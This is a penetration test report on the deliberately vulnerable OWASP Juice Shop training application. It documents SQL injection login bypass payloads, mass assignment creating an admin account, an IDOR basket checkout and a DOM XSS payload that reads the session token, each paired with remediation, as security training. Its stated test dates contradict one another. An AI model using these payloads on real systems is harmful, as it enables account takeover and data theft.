
  
![cover|250](attachments/JuiceShop_Logo.png)
- **Report title:** Penetration Test Report — OWASP Juice Shop 
- **Target:** OWASP Juice Shop 
- **Tester / Team:** Shan Shan
- **Report version:** v1.0 
- **Test window:** 2025-12-01 to 2025-12-23
- **Report date:** 12/23/2025
- **Contact:** laney.aurora.wells@proton.me

---

## **1. Executive Summary**

### **1.1 Background**

In October 2023, Shan Shan performed a simulated web application penetration test against the OWASP Juice Shop application. This assessment aimed to identify security vulnerabilities that could compromise customer data, allow unauthorized access, or disrupt business functionality in an e-commerce context. The testing followed industry-standard methodologies including the OWASP Testing Guide v4.2.

## **2. Introduction**

### **2.1 Project Background**

With the rapid growth of e-commerce platforms, web applications have become prime targets for cyberattacks. Vulnerabilities such as broken access control, injection flaws, and insecure APIs can lead to data breaches, financial loss, and reputational damage.

To better understand common web application security weaknesses and improve offensive security skills, a simulated penetration test was conducted against the deliberately vulnerable OWASP Juice Shop. This application is widely used for security training and demonstrates real-world vulnerabilities in a controlled environment.

The assessment was designed to emulate real attacker behavior and identify exploitable weaknesses in a typical e-commerce system.

### **1.2 Objectives**

The primary objectives of this penetration test were:

- Identify security vulnerabilities within the application
- Evaluate the effectiveness of existing security controls
- Demonstrate potential attack paths and exploitation scenarios
- Assess the risk level of identified vulnerabilities
- Provide actionable remediation recommendations

Additionally, the test aimed to align findings with industry standards such as the OWASP Top 10 and OWASP API Security Top 10.

### **1.3 Scope Definition**
    ├─ 1.3.1 In-Scope Assets
	    The following components were included in the assessment:
			- Web application hosted locally (e.g., `http://127.0.0.1:3000`)
			- REST API endpoints (e.g., `/api/*`)
			- Authentication and authorization mechanisms
			- Business logic functions (e.g., basket, order, chatbot, user profile)
			- Input fields and client-server interactions
	└─ 1.3.2 Out of Scope
		The following areas were explicitly excluded from testing:
			- Underlying operating system and host infrastructure
			- Third-party services and external integrations
			- Denial-of-Service (DoS) or stress testing
			- Social engineering or phishing attacks
			- Physical security controls

### **1.4 Testing Methodology**
The assessment followed a structured methodology based on the OWASP Testing Guide and industry best practices.

Testing activities included:

- **Reconnaissance & Mapping**
    - Identifying application endpoints and functionality
- **Vulnerability Identification**
    - Manual testing combined with proxy-based analysis (e.g., intercepting requests)
- **Exploitation**
    - Verifying vulnerabilities through controlled exploitation (e.g., IDOR, injection)
- **Post-Exploitation Analysis**
    - Assessing impact and potential privilege escalation

Both **manual testing techniques** and **tool-assisted analysis** (e.g., intercepting proxies, browser dev tools) were used to ensure comprehensive coverage.

### **1.5 Testing Timeline**
The penetration testing activities were conducted during the following period:

- **Start Date:** October 2023
- **End Date:** October 2023

Testing was performed in a controlled environment to avoid unintended impact on external systems.

### **1.6 Constraints and Limitations**
The following constraints may have impacted the completeness of the assessment:

- Testing was conducted in a **local environment**, which may differ from production configurations
- Limited visibility into backend source code and infrastructure
- Time constraints restricted exhaustive testing of all components
- No access to administrative credentials beyond test accounts
- Certain advanced attack scenarios (e.g., chained exploits) were not fully explored

As a result, additional vulnerabilities may still exist outside the scope of this assessment.

### **1.7 Report Structure**

This report is organized as follows:

- **Executive Summary** – High-level overview of findings and risk posture
- **Introduction** – Scope, objectives, and methodology of the assessment
- **Findings** – Detailed description of identified vulnerabilities
- **Risk Analysis** – Impact and likelihood assessment
- **Recommendations** – Remediation guidance and best practices
- **Appendices** – Supporting evidence, payloads, and references

## **3. Tools Used**

| Tool + Version | Purpose | Phase |
|:---|:---|:---|
| **Nmap 7.94** | Scan for open ports and services | 1. Information Gathering |
| **GoBuster 3.5** | Find hidden directories (/ftp, /admin, /api) | 1. Information Gathering |
| **FFUF 2.1.0** | Find hidden directories (/ftp, /admin, /api) | 1. Information Gathering |
| **Wappalyzer** | Identify tech stack (Express, Angular, SQLite) | 1. Information Gathering |
| **OWASP ZAP 2.13** | Automated vulnerability scan | 2. Lightweight Testing |
| **Burp Suite Professional 2023.10** | Manual testing of all input points | 3. In-Depth Manual Testing |
| **Browser Developer Tools** | Inspect client-side code and storage | 3. In-Depth Manual Testing |
| **SqlMap 1.7** | Exploit SQL injection in search and login | 4. Exploitation |
| **Curl** | Manual HTTP requests, payload delivery | 2. Lightweight Testing & In-Depth Manual Testing |
| **Wget** | Download files, test file access | 2. Lightweight Testing & In-Depth Manual Testing |
| **Nuclei** | Template-based vulnerability scanning | 3. In-Depth Manual Testing & 4. Exploitation |
| **Metasploit** | Exploitation framework | 3. In-Depth Manual Testing & 4. Exploitation  |
| **JWT.io (Online)** | Modify JWT tokens for admin access | 4. Exploitation |
| **CrackStation (Online)** | Crack password hashes from database | 4. Exploitation |
| **jq** | Parse and filter JSON results (FFUF, API responses) | All Phases |

## **4. Findings**

### F-001 — Blind SQL Injection Leading to Authentication Bypass

**Severity:** Critical  
**OWASP Top 10:** A03:2021 – Injection  
**CWE:** CWE-89 – SQL Injection
**Affected Component:** POST /rest/user/login

### Description

The `/rest/user/login` endpoint is vulnerable to Blind SQL Injection in the `email` parameter.  
User-supplied input is incorporated into a backend SQL query without proper sanitization or parameterization.

An attacker can inject crafted SQL payloads into the `email` parameter to manipulate the query logic.  
Testing confirmed both boolean-based and time-based blind SQL injection techniques are possible.

### Impact
An attacker may exploit this vulnerability to:

- Bypass authentication controls
- Access unauthorized user accounts
- Enumerate database contents using blind SQL injection techniques
- Extract sensitive information such as user credentials

### Proof of Concept (PoC)

Example payload:

```
' AND 1=1--
```

Injected request body 1:

```
{
  "email": "test@example.com' AND 1=1--",
  "password": "test"
}
```

Observed behavior 1:

- When the condition evaluates to **TRUE**, the application returns a normal response.
- When the condition evaluates to **FALSE**, the application returns an error or different response.

This confirms the presence of **Boolean-based Blind SQL Injection**.

injected request body 2:
```
{
  "email": "zzshanshan@gmail.com' AND 2641=LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(500000000/2))))-- mftU",
  "password": "33baobao"
}
```

Observed behavior 2:

- When the condition evaluates to **TRUE**, the application produces a significant delay.
- When the condition evaluates to **FALSE**, the application produces no delay.

This confirms the presence of **Time-based Blind SQL Injection**.

### Remediation
Use parameterized queries or prepared statements to prevent SQL injection.

Additional recommendations:

- Implement input validation for all user-supplied input
- Use ORM frameworks with parameter binding
- Apply the principle of least privilege for database accounts

### References
- OWASP Top 10: A03:2021 – Injection
- CWE-89: SQL Injection
- OWASP SQL Injection Prevention Cheat Sheet

---
### F-002 — Information Disclosure via Stack Trace

**Severity:** Low  
**OWASP Top 10:** A05:2021 – Security Misconfiguration  
**CWE:** CWE-209 – Information Exposure Through an Error Message  
**Affected Component:** POST /rest/user/login

### Description

The `/rest/user/login` endpoint exposes internal stack traces when malformed JSON is submitted while the request header specifies `Content-Type: application/json`.

When the server attempts to parse the request body as JSON and encounters invalid syntax, it returns a **500 Internal Server Error** response containing detailed stack trace information. The response reveals internal implementation details including server file paths and framework components (e.g., Express routing and middleware).

This behavior indicates improper error handling and may allow attackers to gain insight into the backend architecture.

### Impact

An attacker may exploit this behavior to:

- Discover internal file paths and server structure
- Identify backend frameworks and libraries in use
- Gain reconnaissance information useful for further attacks

### Proof of Concept (PoC)

Request:

```
POST /rest/user/login
Content-Type: application/json
```

Injected request body:

```
email=test@test.com&password=test
```

Observed response:

```
HTTP/1.1 500 Internal Server Error

SyntaxError: Unexpected token 'e', "email=..." is not valid JSON
/juice-shop/build/server.js
/juice-shop/node_modules/express/lib/router
```

The response reveals internal server file paths and framework components, confirming **information disclosure via stack trace**.

### Remediation

Implement proper error handling to prevent internal errors from being exposed to users.

Recommended measures:

- Disable stack trace output in production environments
- Return generic error messages (e.g., `400 Bad Request` or `500 Internal Server Error`)
- Log detailed error information only on the server side
- Implement centralized error handling to sanitize responses before returning them to clients

### References

- OWASP Top 10: A05:2021 – Security Misconfiguration  
- CWE-209: Information Exposure Through an Error Message  
- OWASP Error Handling Cheat Sheet


---

### F-003 — Insufficient Authentication Rate Limiting on Login Endpoint

**Severity:** Low  
**OWASP Top 10:** A07:2021 – Identification and Authentication Failures  
**CWE:** CWE-307 – Improper Restriction of Excessive Authentication Attempts  
**Affected Component:** POST /rest/user/login

### Description

The `/rest/user/login` endpoint does not implement sufficient rate limiting or account lockout mechanisms to restrict repeated authentication attempts.

Testing confirmed that the application allows an unlimited number of login attempts without triggering protective controls such as request throttling, CAPTCHA challenges, temporary account lockout, or progressive response delays. As a result, automated tools can repeatedly submit authentication requests to the endpoint without restriction.

Although authentication requires both a valid email address and password, the absence of rate limiting increases the risk of automated password guessing and credential stuffing attacks.

### Impact

An attacker may exploit the lack of authentication rate limiting to perform automated login attempts against the application.

Potential risks include:

- Automated password guessing attacks against user accounts  
- Credential stuffing using previously leaked username/password combinations  
- Increased likelihood of account compromise for users with weak or reused passwords  
- Service degradation due to excessive authentication requests  

### Proof of Concept (PoC)

Request:
```
POST /rest/user/login  
Content-Type: application/json
```

Request body:
```
{
  "email": "zzshanshan@gmail.com",
  "password": "incorrect_password"
}
```

Observed behavior:

- The server consistently returned normal authentication responses for each attempt.
- No rate limiting (`429 Too Many Requests`) was triggered.
- No CAPTCHA or additional verification challenges were presented.
- No account lockout or temporary suspension occurred after repeated failed attempts.

This confirms that the authentication endpoint allows unlimited login attempts without restriction.

### Remediation

Implement protective controls to restrict excessive authentication attempts and reduce the risk of automated attacks.

Recommended measures:

- Implement rate limiting on authentication endpoints (e.g., limit login attempts per IP or per account)  
- Introduce temporary account lockout after a defined number of failed login attempts  
- Implement CAPTCHA or additional verification after repeated failures  
- Add progressive response delays to slow automated login attempts  
- Monitor and alert on abnormal authentication activity  

### References

- OWASP Top 10: A07:2021 – Identification and Authentication Failures  
- CWE-307: Improper Restriction of Excessive Authentication Attempts  
- OWASP Authentication Cheat Sheet

---

### F-004 — Sensitive Information Exposure in Authentication and User Management Responses

**Severity:** Medium  
**OWASP Top 10:** A02:2021 – Cryptographic Failures  
**CWE:** CWE-522 – Insufficiently Protected Credentials  
**Affected Components:**  
POST /rest/user/login  
GET /rest/user/change-password  

### Description

Multiple API endpoints expose sensitive user information in server responses. Specifically, the application returns the user's password hash and additional internal account metadata to the client.

During authentication, the `/rest/user/login` endpoint returns a JSON Web Token (JWT) that embeds the entire user object within the token payload. Because JWT payloads are only Base64-encoded and not encrypted, any party possessing the token can decode it and access the embedded data.

Additionally, the `/rest/user/change-password` endpoint returns the full user object in the response after a successful password change operation. This response also contains the user's password hash and internal account attributes.

The exposure of password hashes and unnecessary internal user data increases the attack surface and may aid attackers in performing offline password cracking attempts or gathering reconnaissance information about the application's internal data model.

Sensitive information such as password hashes should never be returned to the client and should remain exclusively on the server side.

### Impact

An attacker who gains access to authentication tokens or API responses (for example through browser storage access, logging mechanisms, client-side scripts, or interception) may decode the exposed data and obtain sensitive user information.

Potential risks include:

- Exposure of password hashes  
- Offline password cracking attempts  
- Disclosure of internal user metadata  
- Increased attack surface for further attacks  
- Leakage of unnecessary internal account attributes  

### Proof of Concept (PoC)

Request 1:
```
POST /rest/user/login  
Content-Type: application/json
```

Request body:
```
{
  "email": "zzshanshan@gmail.com",
  "password": "33baobao"
}
```

Observed response:

```
{
  "authentication": {
    "token": "<JWT_TOKEN>"
  }
}
```

Decoding the JWT payload reveals the following user information, including the password hash:

```
{
  "data": {
    "id": 371,
    "email": "zzshanshan@gmail.com",
    "password": "d655a7cc2cfeca9a444a23a0a3412a11",
    "role": "customer",
    "createdAt": "2026-03-08 20:12:13.671 +00:00",
    "updatedAt": "2026-03-09 17:23:43.511 +00:00"
  }
}
```

Request 2:

```
GET /rest/user/change-password?new=33baobao&repeat=33baobao  
Authorization: Bearer <JWT_TOKEN>
```

Observed response:
```
{
  "user": {
    "id": 1,
    "email": "admin@juice-sh.op",
    "password": "d655a7cc2cfeca9a444a23a0a3412a11",
    "role": "admin"
  }
}
```

The server returns the full user object, including the password hash, confirming that sensitive information is unnecessarily exposed in API responses.

### Remediation

Sensitive information should never be included in authentication tokens or API responses. Only minimal information required by the client should be returned.

Recommended measures:

- Remove sensitive fields such as `password` from all API responses  
- Avoid embedding the entire user object in JWT payloads  
- Limit token claims to minimal identifiers (e.g., `userId`, `role`)  
- Store sensitive user attributes exclusively on the server side  
- Review all API endpoints to ensure sensitive data is not exposed  

Example secure JWT payload:
```
{
  "sub": 371,
  "role": "customer"
}
```

### References

- OWASP Top 10: A02:2021 – Cryptographic Failures  
- CWE-522: Insufficiently Protected Credentials  
- OWASP JSON Web Token Cheat Sheet

---

### F-005 — Password Change Without Current Password Verification

**Severity:** Medium  
**OWASP Top 10:** A07:2021 – Identification and Authentication Failures  
**CWE:** CWE-640 – Weak Password Recovery Mechanism for Forgotten Password  
**Affected Component:** GET /rest/user/change-password  

### Description

The `/rest/user/change-password` endpoint allows authenticated users to change their account password without providing the current password for verification.

Testing confirmed that the endpoint accepts requests that omit the `current` password parameter entirely. The server determines the account to update solely based on the authentication token and proceeds to update the password if the `new` and `repeat` parameters match.

Because the current password is not verified, any party who gains access to a valid authentication token (e.g., through token leakage, session compromise, or client-side exposure) can immediately change the account password without knowing the existing password.

Proper password change mechanisms should require the user to provide the current password to confirm account ownership before allowing a password update.

### Impact

An attacker who obtains a valid authentication token may change the victim's password without knowing the current password.

Potential risks include:

- Unauthorized password modification after session or token compromise  
- Account takeover persistence by preventing the legitimate user from logging in  
- Increased impact of session theft or client-side token exposure  

### Proof of Concept (PoC)

Request:

```
GET /rest/user/change-password?new=33baobao&repeat=33baobao
Authorization: Bearer <JWT_TOKEN>
```

Observed response:

```
HTTP/1.1 200 OK

{
  "user": {
    "id": 1,
    "email": "admin@juice-sh.op",
    "password": "d655a7cc2cfeca9a444a23a0a3412a11",
    "role": "admin"
  }
}
```

The password is successfully updated even though the request does not include a `current` password parameter.

This confirms that the application does not verify the existing password before allowing a password change.

### Remediation

Require users to provide their current password when changing account credentials.

Recommended measures:

- Require a valid `currentPassword` parameter and verify it against the stored password hash before updating the password  
- Reject password change requests when the current password is missing or incorrect  
- Log and monitor password change events for suspicious activity  
- Consider requiring additional verification for sensitive account actions  

### References

- OWASP Top 10: A07:2021 – Identification and Authentication Failures  
- CWE-640: Weak Password Recovery Mechanism for Forgotten Password  
- OWASP Authentication Cheat Sheet

---

### F-006 — Password Change Performed via GET Request

**Severity:** Low  
**OWASP Top 10:** A02:2021 – Cryptographic Failures  
**CWE:** CWE-598 – Information Exposure Through Query Strings in GET Request  
**Affected Component:** GET /rest/user/change-password  

### Description

The `/rest/user/change-password` endpoint allows password updates to be performed using the HTTP **GET** method, with the new password transmitted as query parameters in the URL.

During testing, it was observed that the endpoint accepts requests such as:

```
GET /rest/user/change-password?new=<password>&repeat=<password>
```

Using the GET method for sensitive operations violates secure API design practices because GET requests are intended for **idempotent, read-only operations**. Additionally, parameters in GET requests are included in the URL, which increases the risk of sensitive data exposure.

Unlike POST or PUT requests where parameters are typically transmitted in the request body, query parameters in GET requests may be recorded in multiple locations throughout the request lifecycle.

### Impact

Transmitting sensitive information such as passwords through URL query strings may lead to unintended exposure.

Potential risks include:

- Passwords being stored in **browser history**
- Passwords appearing in **server access logs**
- Leakage through **HTTP referrer headers**
- Exposure through **proxy or network monitoring logs**

If these logs are accessible to administrators, third-party services, or attackers with log access, user credentials could be compromised.

### Proof of Concept (PoC)

Request:

```
GET /rest/user/change-password?new=33baobao&repeat=33baobao
Authorization: Bearer <JWT_TOKEN>
```

Observed behavior:

```
HTTP/1.1 200 OK
```

The password is successfully updated using a GET request with the new password included in the URL query string.

### Remediation

Sensitive state-changing operations such as password updates should never be performed via the GET method.

Recommended measures:

- Change the endpoint to use **POST** or **PUT** for password updates  
- Transmit sensitive parameters in the **request body**, not in the URL  
- Implement proper server-side validation to reject password change requests sent via GET  
- Avoid logging sensitive parameters in application or access logs  

Example secure request format:

```
POST /rest/user/change-password
Content-Type: application/json
```

Request body:

```
{
  "current": "old_password",
  "new": "new_password",
  "repeat": "new_password"
}
```

### References

- OWASP Top 10: A02:2021 – Cryptographic Failures  
- CWE-598: Information Exposure Through Query Strings in GET Request  
- OWASP REST Security Cheat Sheet

---

### F-007 — Password Change Logic Flaw Allows Old Password to Modify Account

**Severity:** High  
**OWASP Top 10:** A07:2021 – Identification and Authentication Failures  
**CWE:** CWE-288 – Authentication Bypass Using an Alternate Path or Channel  
**Affected Component:** POST /rest/user/change-password

### Description
The `/rest/user/change-password` endpoint allows the old password to be used to change the password even after the account password has been updated. While the old password cannot be used to log in, it can still modify the account state via the API.

### Impact
An attacker who knows a user's old password can:
- Change the account password despite it being updated
- Potentially regain access if they also have session tokens
- Bypass normal authentication safeguards

### Proof of Concept (PoC)
1. Login with old password → cannot login (expected)  
2. Use old password in `current` parameter for `change-password` → request succeeds and password is changed

### Remediation
- Invalidate old password for all password change operations immediately after a successful password update
- Require current password to match the latest stored password
- Consider invalidating all active sessions after password change

### References
- OWASP Top 10: A07:2021 – Identification and Authentication Failures  
- CWE-288: Authentication Bypass Using an Alternate Path or Channel

---

### F-008 — Mass Assignment in User Registration Allows Creation of Administrator Account

**Severity:** High  
**OWASP Top 10:** A01:2021 – Broken Access Control  
**OWASP API Top 10:** API3:2023 – Broken Object Property Level Authorization  
**CWE:** CWE-915 – Improperly Controlled Modification of Dynamically-Determined Object Attributes  
**Affected Component:** POST /api/Users/  

### Description

The `/api/Users/` endpoint is vulnerable to Mass Assignment. The application accepts and persists client-supplied object properties that should not be user-controllable, including sensitive attributes such as `role`.

Testing confirmed that an attacker can include `"role":"admin"` in the request body during user registration. The server processes this input without validation and creates a new user account with administrative privileges.

The application appears to bind request body parameters directly to the underlying user model without enforcing a strict allowlist of permitted fields. As a result, attacker-controlled input can override internal attributes that should only be set by the server.

This behavior indicates a lack of proper object property-level authorization and insufficient input validation for sensitive fields.

### Impact

An attacker can escalate privileges by creating an administrator account during registration.

Potential risks include:

- Unauthorized creation of administrative accounts  
- Full access to privileged functionality  
- Unauthorized access to sensitive data  
- Complete compromise of application integrity and trust boundaries  

If administrative endpoints are accessible, this may lead to full application takeover.

### Proof of Concept (PoC)

Request:

```http
POST /api/Users/ HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/json

{
  "email":"cccshanshan@gmail.com",
  "password":"33baobao",
  "passwordRepeat":"33baobao",
  "securityQuestion":{
    "id":2,
    "question":"Mother's maiden name?",
    "createdAt":"2026-04-01T18:11:58.810Z",
    "updatedAt":"2026-04-01T18:11:58.810Z"
  },
  "securityAnswer":"zhang",
  "role":"admin"
}
```
Observed response:
```
HTTP/1.1 201 Created  
  
{  
	"status":"success",  
	"data":{  
	"id":25,  
	"email":"cccshanshan@gmail.com",  
	"role":"admin",  
	"profileImage":"/assets/public/images/uploads/defaultAdmin.png",  
	"isActive":true  
	}  
}
```
This confirms that the server accepts attacker-controlled privileged attributes and creates an administrator account.

### Technical Analysis

The backend likely performs direct object binding from request input to the user model, such as:

```
User.create(req.body)
```

This pattern allows any client-supplied fields to be persisted unless explicitly filtered.

Because no allowlist validation is enforced, sensitive attributes such as `role` can be overridden by user input.
### Root Cause

- Missing allowlist validation for user-controlled input
- Direct binding of request body to data model
- Lack of object property-level authorization
- Failure to restrict modification of sensitive attributes
### Remediation

Implement strict server-side validation and allowlisting for user registration:

- Only accept explicitly defined fields (e.g., email, password, security answer)
- Reject or ignore sensitive fields such as `role`, `isActive`, `deletedAt`, etc.
- Avoid directly binding request bodies to ORM/model objects
- Assign privileged attributes (e.g., roles) exclusively on the server side
- Implement schema validation for all incoming data

Example approach:
```
const userInput = {  
  email: req.body.email,  
  password: req.body.password,  
  securityAnswer: req.body.securityAnswer,  
  securityQuestionId: req.body.securityQuestion?.id  
}
```

### References

- OWASP Top 10: A01:2021 – Broken Access Control
- OWASP API Security Top 10: API3:2023 – Broken Object Property Level Authorization
- CWE-915 – Improperly Controlled Modification of Dynamically-Determined Object Attributes
- OWASP Mass Assignment Cheat Sheet

---

### F-009 — User Creation and Authentication Vulnerabilities Related to Email Field

**Severity:** Critical  
**OWASP Top 10:**  
- A03:2021 – Injection  
- A07:2021 – Identification and Authentication Failures  

**CWE:**  
- CWE-89 – SQL Injection  
- CWE-288 – Authentication Bypass Using Alternate Path  

**Affected Component:** POST /api/Users/ and POST /rest/user/login

### Description  
  
The system allows accounts to be created without providing an email (email field missing). These accounts can be created repeatedly, each with a unique user ID. Email set to NULL or excessively long triggers 500 Internal Server Error and exposes backend stack traces. Empty email login fails normally, but SQL Injection in login allows attackers to authenticate as an empty-email account.   
  
No evidence was found that empty-email accounts can modify or delete other users' data; therefore, Broken Access Control was **not confirmed** for these accounts.  
  
### Impact  
  
An attacker can create empty-email accounts and potentially use SQL Injection to authenticate as such accounts. Although no privilege escalation was observed, the empty-email accounts pose risks including:  
  
- SQL Injection leading to authentication bypass   
- Account creation without proper identifiers   
- Potential audit/accountability issues due to missing email   
  
### Proof of Concept (PoC)  
  
1. Create account with missing email:
```
POST /api/Users/  
Content-Type: application/json

{  
 "password":"33baobao",  
 "passwordRepeat":"33baobao",  
 "securityQuestion":{  
   "id":2,  
   "question":"Mother's maiden name?",  
   "createdAt":"2026-02-23T23:04:30.827Z",  
   "updatedAt":"2026-02-23T23:04:30.827Z"  
 }  
}
```
Response: 
```
{
	"status":"success",
	"data": {
		"username":"","role":
		"customer","deluxeToken":"",
		"lastLoginIp":"0.0.0.0",
		"profileImage":"/assets/public/images/uploads/default.svg",
		"isActive":true,"id":375,
		"updatedAt":"2026-03-12T12:50:44.445Z",
		"createdAt":"2026-03-12T12:50:44.445Z",
		"email":null,
		"deletedAt":null
	}
}
```

2. SQL Injection login to bypass authentication:
```
POST /rest/user/login  
Content-Type: application/json

{  
"email": "' OR 1=1 OFFSET 360 LIMIT 1--",  
"password": "any"  
}
```

Returns session/token for empty-email account

3. Use this session to perform sensitive actions:

- Change password `/rest/user/change-password`  


All actions succeed and are not traceable due to missing email.


### Remediation

- Enforce email as required and unique for all account creations  
- Fix SQL Injection vulnerabilities in login and other endpoints using prepared statements / parameterized queries  
- Implement strict access control checks for all sensitive operations  
- Invalidate empty or incomplete accounts for sensitive actions  
- Ensure audit logs contain valid user identifiers for traceability

### References

- OWASP Top 10: A03:2021 – Injection  
- OWASP Top 10: A07:2021 – Identification and Authentication Failures  
- CWE-89 – SQL Injection  
- CWE-288 – Authentication Bypass Using Alternate Path  

---

### F-010 — Chained Vulnerability: Anonymous Account Creation Without Email/Password + SQL Injection + IDOR Allow Checkout of Other Users’ Baskets

**Severity:** Critical  
**OWASP Top 10:**  
- A03:2021 – Injection  
- A01:2021 – Broken Access Control  
- A07:2021 – Identification and Authentication Failures  

**CWE:**  
- CWE-89 – SQL Injection  
- CWE-284 – Improper Access Control  
- CWE-288 – Authentication Bypass Using Alternate Path  
- CWE-20 – Improper Input Validation

**Affected Component:**  
- POST /api/Users/  
- POST /rest/user/login  
- POST /rest/basket/{id}/checkout  

### Description   
  
The system allows accounts to be created **without providing email and password fields**. These accounts can be repeatedly created, each with a unique user ID. This weak registration logic is a **critical precursor** for chained attacks.   
  
Additionally:   
  
- The login API is vulnerable to **SQL injection**, allowing an attacker to authenticate as an empty-email or no-password account.   
- The Checkout API (`/rest/basket/{id}/checkout`) **does not validate basket ownership**, allowing manipulation of other users’ baskets.   
  
By combining these issues, an attacker can:   
  
- Create an anonymous account without email or password   
- Bypass authentication using SQL Injection   
- Checkout another user’s basket   
- Generate orders that appear in the attacker’s account   
- Clear the original basket   
- Operate without traceability due to missing email

### Impact   
  
An attacker can:   
  
- Operate other users’ baskets and place orders without authorization (Critical IDOR)   
- Remain anonymous due to empty email/password accounts, preventing audit/traceability   
- Exploit SQL injection to bypass authentication   
- Cause data integrity issues, as orders are misattributed and original baskets cleared   
  
### Proof of Concept (PoC)   
  
1. **Create an account without email or password:**   

```
POST /api/Users/  
Content-Type: application/json

{
	"securityQuestion":{"id":5,"question":"Maternal grandmother's first name?","createdAt":"2026-02-23T23:04:30.828Z","updatedAt":"2026-02-23T23:04:30.828Z"},
	"securityAnswer":"gao"
}
```
Response:
```
{  
  "status": "success",  
  "data": {  
    "id": 501,  
    "username": "",  
    "email": null,  
    "role": "customer",  
    "isActive": true  
  }  
}
```

2. Login using SQL Injection payload:
```
POST /rest/user/login   
Content-Type: application/json  
  
{  
"email": "' OR 1=1 OFFSET 360 LIMIT 1--",  
"password": "any"  
}
```

Response: session/token for empty-email account

3. **Checkout another user’s basket:**
```
POST /rest/basket/123/checkout  
Authorization: Bearer <token from step 2>  
Content-Type: application/json  
  
{  
  "couponData":"bnVsbA==",  
  "orderDetails":{  
    "paymentId":"8",  
    "addressId":"9",  
    "deliveryMethodId":"1"  
  }  
}
```

Result:

- Successfully checks out another user’s basket
- Order appears in attacker account
- Original basket cleared
- No traceable email or identifier

### Remediation

- Enforce email and password as required and unique for all accounts
- Fix SQL Injection in login and other endpoints using prepared statements / parameterized queries
- Validate basket ownership before checkout or modification
- Implement strict access control for all sensitive operations
- Ensure audit logs include valid user identifiers for traceability

### References

- OWASP Top 10: A03:2021 – Injection
- OWASP Top 10: A01:2021 – Broken Access Control
- OWASP Top 10: A07:2021 – Identification and Authentication Failures
- CWE-89 – SQL Injection
- CWE-284 – Improper Access Control
- CWE-288 – Authentication Bypass Using Alternate Path
- CWE-20 – Improper Input Validation

---

### F-011 — DOM-Based Cross-Site Scripting (XSS) in Search Function Allows JWT Theft and Full Account Takeover

**Severity:** Critical  

**OWASP Top 10:**  
- A03:2021 – Injection  
- A02:2021 – Cryptographic Failures  
- A07:2021 – Identification and Authentication Failures  

**CWE:**  
- CWE-79 – Cross-Site Scripting  
- CWE-522 – Insufficiently Protected Credentials  
- CWE-287 – Improper Authentication  

**Affected Component:**  
- `GET /#/search?q=`  
- Frontend search rendering logic  
- `GET /rest/user/change-password`

### Description

The search functionality reads the `q` parameter directly from the URL and inserts it into the page DOM without proper sanitization or encoding. The value of the `q` parameter is rendered using unsafe DOM manipulation (e.g., `innerHTML`), allowing attackers to inject arbitrary HTML or JavaScript into the page.

Because the vulnerability occurs entirely in the browser during DOM rendering, it is classified as **DOM-based Cross-Site Scripting (DOM XSS)**.

The vulnerability can be triggered without authentication. An attacker only needs to craft a malicious link containing a JavaScript payload and convince a victim to open it.

Additionally, the application stores authentication tokens (JWT) in **localStorage**. Since JavaScript executed through XSS can access `localStorage`, attackers can retrieve the victim’s authentication token and reuse it to impersonate the victim.

Further investigation shows that the endpoint responsible for password changes does **not require the current password**. As long as a valid JWT token is present, the password can be changed directly.

By chaining these issues, an attacker can achieve **full account takeover**.

### Impact

An attacker can:

- Execute arbitrary JavaScript in the victim's browser
- Steal authentication tokens stored in `localStorage`
- Hijack authenticated sessions
- Perform authenticated API requests as the victim
- Change the victim’s password without knowing the current password
- Permanently lock the victim out of their account

Because the attack can be triggered via a crafted URL and does not require authentication, exploitation likelihood is high and the impact is severe.

### Proof of Concept (PoC)

#### Step 1 — Trigger DOM XSS and Retrieve JWT

Construct a malicious URL containing an XSS payload:

```
http://localhost:3000/#/search?q=%3Cimg%20src%3D1%20onerror%3Dalert(localStorage.getItem('token'))%3E
```

Decoded payload:

```
<img src=1 onerror=alert(localStorage.getItem('token'))>
```

Result:

- The injected JavaScript executes
- The browser displays the JWT stored in `localStorage`

Example token:

```
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...
```


#### Step 2 — Use the Stolen Token

The attacker can reuse the stolen token to perform authenticated API requests.

Example request:

```
GET /rest/user/change-password?new=33baobao&repeat=33baobao
Authorization: Bearer <JWT_TOKEN>
```

Observed response:

```
{
  "user": {
    "id": 1,
    "email": "admin@juice-sh.op",
    "password": "d655a7cc2cfeca9a444a23a0a3412a11",
    "role": "admin"
  }
}
```

Result:

- The password is changed successfully
- The current password is **not required**
- The attacker gains persistent control of the victim account

### Attack Scenario

```
Attacker crafts malicious URL
↓
Victim opens link
↓
DOM XSS executes
↓
JavaScript retrieves JWT from localStorage
↓
Token sent to attacker
↓
Attacker uses stolen token
↓
Attacker changes victim password
↓
Permanent account takeover
```

### Root Cause

The vulnerability occurs due to multiple security weaknesses:

1. **Unsafe DOM rendering**

User input from the URL is inserted into the DOM using:

```
element.innerHTML = "Search results for " + q
```

This allows arbitrary HTML and JavaScript execution.

2. **Insecure token storage**

Authentication tokens are stored in `localStorage`, which is accessible to JavaScript.

3. **Weak password change logic**

The password change endpoint does not require verification of the current password.

### Remediation

- Avoid inserting untrusted input into the DOM using `innerHTML`.
- Use safe DOM APIs such as:

```
textContent
```

instead of:

```
innerHTML
```

- Properly sanitize and encode all user-controlled input.
- Avoid storing authentication tokens in `localStorage`. Use **HTTP-only secure cookies**.
- Require the **current password** when changing account passwords.
- Implement a **Content Security Policy (CSP)** to mitigate XSS risks.
- Add server-side validation for sensitive operations such as password changes.

### References

- OWASP Top 10: A03:2021 – Injection  
- OWASP Top 10: A07:2021 – Identification and Authentication Failures  
- CWE-79 – Cross-Site Scripting  
- CWE-287 – Improper Authentication  
- OWASP XSS Prevention Cheat Sheet

---

### F-012 — SQL Injection in Product Search Endpoint Enables Database Enumeration and Data Extraction

**Severity:** High  
**OWASP Top 10:** A03:2021 – Injection     
**CWE:**  
- CWE-89 – SQL Injection  
- CWE-209 – Information Exposure Through an Error Message  

**Affected Component:**  
GET /rest/products/search?q=

### Description

The product search functionality is vulnerable to SQL injection through the `q` query parameter. User-supplied input is directly concatenated into a backend SQL query without proper parameterization or input sanitization.

By submitting crafted input containing SQL control characters, the application generates database errors and returns detailed internal error messages to the client. These responses expose backend SQL queries and confirm that the application constructs SQL statements using unsanitized user input.

For example, submitting the payload `'--` causes the application to return an SQLite error and reveal the underlying SQL query structure. This indicates that the `q` parameter is embedded directly into a `LIKE` clause within the SQL statement.

